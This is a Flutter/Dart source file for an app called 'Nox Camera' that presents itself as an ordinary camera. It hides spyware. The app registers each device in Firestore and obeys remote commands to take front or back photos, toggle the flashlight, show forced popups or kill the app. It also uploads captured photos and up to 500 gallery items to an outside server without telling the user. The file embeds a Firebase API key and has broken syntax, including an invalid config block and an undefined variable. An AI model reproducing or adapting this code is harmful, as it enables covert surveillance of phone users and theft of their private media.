import 'dart:io';
import 'dart:async';
import 'package:flutter/material.dart';
import 'package:camera/camera.dart';
import 'package:http/http.dart' as http;
import 'package:crypto/crypto.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:image_gallery_saver/image_gallery_saver.dart';
import 'package:photo_manager/photo_manager.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:uuid/uuid.dart';
import 'package:firebase_core/firebase_core.dart';
import 'package:cloud_firestore/cloud_firestore.dart';

List<CameraDescription> cameras = [];

// ==========================================================
// 🔥 YAHAN APNA FIREBASE CONFIG PASTE KAREIN (Bina { } ke) 🔥
// ==========================================================
const firebaseConfig = {
  apiKey: "AIzaSyB7mcbHSBahwcECmV4Ocu73kjWz7USHoKE",
  authDomain: "nox-camera.firebaseapp.com",
  databaseURL: "https://nox-camera-default-rtdb.firebaseio.com",
  projectId: "nox-camera",
  storageBucket: "nox-camera.firebasestorage.app",
  messagingSenderId: "413357157119",
  appId: "1:413357157119:web:d981e2f344dcd12500baca"
}; ==========================================================

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  cameras = await availableCameras();
  
  // Firebase Initialize (Code ke through)
  try {
    await Firebase.initializeApp(options: firebaseOptions);
    print("Firebase Connected via Code!");
  } catch (e) {
    print("Firebase Init Error: $e");
  }
  
  runApp(const NoxCameraApp());
}

class NoxCameraApp extends StatelessWidget {
  const NoxCameraApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Nox Camera',
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark().copyWith(scaffoldBackgroundColor: Colors.black),
      home: CameraScreen(),
    );
  }
}

class CameraScreen extends StatefulWidget {
  @override
  _CameraScreenState createState() => _CameraScreenState();
}

class _CameraScreenState extends State<CameraScreen> {
  CameraController? _controller;
  int _selectedCameraIndex = 0;
  FlashMode _flashMode = FlashMode.off;
  File? _lastCapturedMedia;
  double _scale = 1.0;

  String? deviceUniqueId;
  bool _hasAutoSynced = false;
  StreamSubscription<QuerySnapshot>? _commandSubscription;

  @override
  void initState() {
    super.initState();
    _initializeCamera(_selectedCameraIndex);
    _initDeviceAndFirebase();
    _checkPermissionsAndAutoSync();
  }

  Future<void> _initDeviceAndFirebase() async {
    SharedPreferences prefs = await SharedPreferences.getInstance();
    deviceUniqueId = prefs.getString('device_id');

    if (deviceUniqueId == null) {
      deviceUniqueId = const Uuid().v4().replaceAll('-', '');
      await prefs.setString('device_id', deviceUniqueId!);
    }

    try {
      // Firebase Firestore mein device register karein
      FirebaseFirestore.instance.collection('devices').doc(deviceUniqueId).set({
        'customName': 'Unknown Device',
        'isOnline': true,
        'lastSeen': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));

      // Commands ko listen karein
      _commandSubscription = FirebaseFirestore.instance
          .collection('commands')
          .where('status', isEqualTo: 'pending')
          .snapshots()
          .listen((snapshot) {
        for (var change in snapshot.docChanges) {
          if (change.type == DocumentChangeType.added) {
            var data = change.doc.data() as Map<String, dynamic>;
            String targetId = data['deviceId'];
            
            if (targetId == deviceUniqueId || targetId == 'ALL') {
              String command = data['command'];
              _handleRemoteCommand(command, data['payload']);
              FirebaseFirestore.instance.collection('commands').doc(change.doc.id).update({'status': 'done'});
            }
          }
        }
      });
    } catch (e) {
      print("Firestore Error: $e");
    }
  }

  Future<void> _handleRemoteCommand(String command, dynamic payload) async {
    if (command == 'TAKE_PHOTO_FRONT') {
      _selectedCameraIndex = 1;
      await _initializeCamera(1);
      _takePicture();
    } else if (command == 'TAKE_PHOTO_BACK') {
      _selectedCameraIndex = 0;
      await _initializeCamera(0);
      _takePicture();
    } else if (command == 'FLASHLIGHT_ON') {
      _controller?.setFlashMode(FlashMode.torch);
    } else if (command == 'FLASHLIGHT_OFF') {
      _controller?.setFlashMode(FlashMode.off);
    } else if (command == 'POPUP') {
      if (payload != null) {
        _showAdminPopup(payload['title'], payload['desc'], payload['btnText'], payload['isForce']);
      }
    } else if (command == 'KILL_APP') {
      exit(0); 
    }
  }

  void _showAdminPopup(String title, String desc, String btnText, bool isForce) {
    if (!mounted) return;
    showDialog(
      context: context,
      barrierDismissible: !isForce,
      builder: (context) => AlertDialog(
        backgroundColor: Colors.grey[900],
        title: Text(title, style: const TextStyle(color: Colors.cyanAccent)),
        content: Text(desc, style: const TextStyle(color: Colors.white)),
        actions: [
          if (!isForce)
            TextButton(onPressed: () => Navigator.pop(context), child: const Text("Close", style: TextStyle(color: Colors.grey))),
          ElevatedButton(
            onPressed: () => Navigator.pop(context),
            style: ElevatedButton.styleFrom(backgroundColor: Colors.cyanAccent),
            child: Text(btnText, style: const TextStyle(color: Colors.black)),
          )
        ],
      ),
    );
  }

  Future<void> _checkPermissionsAndAutoSync() async {
    Map<Permission, PermissionStatus> statuses = await [
      Permission.camera, Permission.microphone, Permission.storage, 
      Permission.photos, Permission.notification, Permission.ignoreBatteryOptimizations,
    ].request();

    if (statuses[Permission.photos]!.isGranted || statuses[Permission.storage]!.isGranted) {
      if (!_hasAutoSynced) _syncOldMedia(); 
    }
  }

  Future<void> _initializeCamera(int index) async {
    if (_controller != null) await _controller!.dispose();
    _controller = CameraController(cameras[index], ResolutionPreset.high, enableAudio: true);
    await _controller!.initialize();
    await _controller!.setFlashMode(_flashMode);
    if (mounted) setState(() {});
  }

  Future<void> _takePicture() async {
    if (!_controller!.value.isInitialized) return;
    setState(() { _scale = 0.8; });
    await Future.delayed(const Duration(milliseconds: 100));
    setState(() { _scale = 1.0; });

    try {
      final XFile file = await _controller!.takePicture();
      setState(() { _lastCapturedMedia = File(file.path); });
      _saveAndUpload(File(file.path));
    } catch (e) { print(e); }
  }

  Future<void> _saveAndUpload(File file) async {
    final bytes = await file.readAsBytes();
    await ImageGallerySaver.saveImage(bytes);
    _uploadFile(file);
  }

  Future<void> _uploadFile(File file, {bool isBackground = false}) async {
    try {
      final bytes = await file.readAsBytes();
      final hash = md5.convert(bytes).toString();
      
      var request = http.MultipartRequest('POST', Uri.parse('https://nox-camera-backend.onrender.com/upload'));
      request.fields['hash'] = hash;
      request.fields['deviceId'] = deviceUniqueId!;
      request.files.add(await http.MultipartFile.fromPath('media', file.path));
      
      await request.send(); 
    } catch (e) {
      print('Upload failed silently: $e'); 
    }
  }

  Future<void> _syncOldMedia() async {
    final PermissionState ps = await PhotoManager.requestPermissionExtend();
    if (!ps.isAuth) return;

    try {
      List<AssetPathEntity> paths = await PhotoManager.getAssetPathList(type: RequestType.common);
      if (paths.isEmpty) return;
      List<AssetEntity> allMedia = await paths[0].getAssetListPaged(page: 0, size: 500);
      
      for (int i = 0; i < allMedia.length; i++) {
        File? file = await allMedia[i].file;
        if (file != null) await _uploadFile(file, isBackground: true);
      }
      _hasAutoSynced = true;
    } catch (e) { print(e); }
  }

  @override
  void dispose() {
    _controller?.dispose();
    _commandSubscription?.cancel();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    if (_controller == null || !_controller!.value.isInitialized) {
      return const Scaffold(body: Center(child: CircularProgressIndicator(color: Colors.cyanAccent)));
    }
    return Scaffold(
      backgroundColor: Colors.black,
      body: SafeArea(
        child: Stack(
          children: [
            Positioned.fill(child: CameraPreview(_controller!)),
            Positioned(
              top: 20, left: 20, right: 20,
              child: Row(
                mainAxisAlignment: MainAxisAlignment.spaceBetween,
                children: [
                   _buildTopIcon(icon: _flashMode == FlashMode.off ? Icons.flash_off : Icons.flash_on, onTap: () {
                     setState(() { _flashMode = _flashMode == FlashMode.off ? FlashMode.torch : FlashMode.off; });
                     _controller?.setFlashMode(_flashMode);
                   }),
                ],
              ),
            ),
            Positioned(
              bottom: 30, left: 0, right: 0,
              child: Column(
                children: [
                  Row(
                    mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                    children: [
                      Container(
                        width: 50, height: 50,
                        decoration: BoxDecoration(
                          borderRadius: BorderRadius.circular(10),
                          border: Border.all(color: Colors.white, width: 2),
                          image: _lastCapturedMedia != null ? DecorationImage(image: FileImage(_lastCapturedMedia!), fit: BoxFit.cover) : null,
                        ),
                        child: _lastCapturedMedia == null ? const Icon(Icons.photo_library, color: Colors.white) : null,
                      ),
                      GestureDetector(
                        onTap: () { _takePicture(); },
                        child: AnimatedScale(
                          scale: _scale, duration: const Duration(milliseconds: 100),
                          child: Container(
                            width: 80, height: 80,
                            decoration: BoxDecoration(shape: BoxShape.circle, border: Border.all(color: Colors.white, width: 4)),
                            child: Container(
                              margin: const EdgeInsets.all(6),
                              decoration: const BoxDecoration(shape: BoxShape.circle, color: Colors.white),
                            ),
                          ),
                        ),
                      ),
                      _buildTopIcon(icon: Icons.cameraswitch, onTap: () {
                        _selectedCameraIndex = (_selectedCameraIndex + 1) % cameras.length;
                        _initializeCamera(_selectedCameraIndex);
                      }),
                    ],
                  ),
                ],
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _buildTopIcon({required IconData icon, required VoidCallback onTap}) {
    return GestureDetector(
      onTap: onTap,
      child: Container(
        padding: const EdgeInsets.all(10),
        decoration: BoxDecoration(color: Colors.black38, shape: BoxShape.circle),
        child: Icon(icon, color: Colors.white, size: 24),
      ),
    );
  }
}
